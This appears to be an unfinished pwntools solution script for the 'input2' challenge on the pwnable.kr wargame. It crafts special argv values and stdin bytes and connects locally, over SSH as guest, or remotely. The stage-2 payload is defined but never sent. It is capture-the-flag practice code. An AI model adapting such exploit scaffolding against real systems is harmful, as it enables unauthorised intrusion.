import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()


pay = ['./input2']
pay.extend(['A'] * (ord('A') - 1))
pay.append('\x00')
pay.append('\x20\x0a\x0d')
pay.extend(['B'] * (100 - len(pay)))

PROG = pay
host, port = 'pwnable.kr', 2222

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(PROG, 'input2', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d)


### ------------------ EXPLOIT ------------------ ###

r = start()

#r.ru('Stage 1 clear!')
pay1 = b'\x00\x0a\x00\xff'
r.sl(pay1)

pay2 = b'\x00\x0a\x02\xff'


r.interactive()
